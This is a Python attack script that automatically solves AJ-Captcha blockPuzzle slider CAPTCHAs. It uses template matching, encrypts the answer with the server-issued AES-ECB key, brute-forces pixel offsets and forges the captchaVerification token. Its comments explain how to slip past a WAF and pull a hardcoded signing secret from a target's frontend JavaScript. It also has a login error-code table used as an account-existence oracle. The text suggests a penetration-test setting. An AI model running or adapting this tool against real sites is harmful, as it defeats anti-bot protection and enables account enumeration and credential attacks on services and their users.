#!/usr/bin/env python3
# ANJI-plus / AJ-Captcha blockPuzzle 自动求解（模板匹配 + AES-ECB）
# 依赖: pip install opencv-python numpy pycryptodome requests
# 用法: python3 cap_solver.py <base_url> [--anji-path /api/common/imgcode/captchaEx]
#       若目标有 WAF，请在 request() 里加反斜杠路径替换与业务签名头（本靶标需 X-KK-*，
#       secret 硬编码在前端 JS 中；换站时自行从前端 bundle grep KAPTCHA/secret）
import base64, json, sys, random, string
import cv2, numpy as np
import requests
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad

UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"

def b64img(s):
    if "," in s:
        s = s.split(",", 1)[1]
    return cv2.imdecode(np.frombuffer(base64.b64decode(s), np.uint8), cv2.IMREAD_UNCHANGED)

def find_gap(orig, jig):
    """返回候选 gapX 列表（按匹配度排序）"""
    if jig.shape[2] == 4:
        mask = jig[:, :, 3]
        tmpl = jig[:, :, :3]
    else:
        mask = None
        tmpl = jig
    res = cv2.matchTemplate(orig, tmpl, cv2.TM_SQDIFF, mask=mask)
    res = np.where(np.isfinite(res), res, np.inf)
    flat = res.ravel()
    order = flat.argsort()[:12]
    xs = []
    for idx in order:
        y, x = np.unravel_index(idx, res.shape)
        if all(abs(x - v) > 4 for v in xs):
            xs.append(int(x))
        if len(xs) >= 4:
            break
    return xs

def aes_ecb_b64(plain: str, key: str) -> str:
    c = AES.new(key.encode(), AES.MODE_ECB)
    return base64.b64encode(c.encrypt(pad(plain.encode(), 16))).decode()

def rand_uid(n=8):
    return "".join(random.choice(string.ascii_lowercase + string.digits) for _ in range(n))

class Anji:
    def __init__(self, base, path="/api/common/imgcode/captchaEx"):
        self.base, self.path = base.rstrip("/"), path
        self.s = requests.Session()
        self.s.headers.update({"User-Agent": UA})

    def get(self):
        r = self.s.post(self.base + self.path + "/get", json={
            "captchaType": "blockPuzzle", "clientUid": rand_uid(), "ts": 1}, timeout=15)
        return r.json()

    def check(self, point_json, token, secret_key):
        r = self.s.post(self.base + self.path + "/check", json={
            "captchaType": "blockPuzzle",
            "pointJson": aes_ecb_b64(point_json, secret_key),
            "token": token, "clientUid": rand_uid(), "ts": 1}, timeout=15)
        return r.json()

    def solve(self, tries=5):
        for attempt in range(tries):
            j = self.get()
            if j.get("code") != 0:
                print(f"[-] get failed: {j}"); continue
            d = j["repData"]
            token, key = d["token"], d["secretKey"]
            orig = b64img(d["originalImageBase64"]); jig = b64img(d["jigsawImageBase64"])
            for x in find_gap(orig, jig):
                for dx in (0, 1, -1, 2, -2, 3, -3):
                    pj = json.dumps({"x": x + dx, "y": 5}, separators=(",", ":"))
                    ck = self.check(pj, token, key)
                    if ck.get("repCode") == "0000" or ck.get("success") is True:
                        print(f"[+] SOLVED attempt={attempt} x={x+dx} -> {ck}")
                        # 业务口要的 captchaVerification
                        cv = base64.b64encode(
                            AES.new(key.encode(), AES.MODE_ECB).encrypt(
                                pad((pj + "---" + token).encode(), 16))).decode()
                        return {"token": token, "secretKey": key, "pointJson": pj,
                                "captchaVerification": cv}
                    print(f"[-] x={x+dx} -> {ck}")
        return None

# ---- 账号存在性预言机：同接口面 v3/login，password 任意 md5 ----
ORACLE = {
    "10001": "不存在/异常（需阴性对照）",
    "22112": "存在（待验证码）",
    "22008": "存在（账号异常/风控）",
    "22064": "存在（已触发频控）",
    "22001": "用户名或密码错误（存在性不确定，见于 lg/v4、lg/v5 遗留端点）",
}

if __name__ == "__main__":
    base = sys.argv[1] if len(sys.argv) > 1 else "https://TARGET"
    a = Anji(base)
    res = a.solve()
    print("RESULT", res)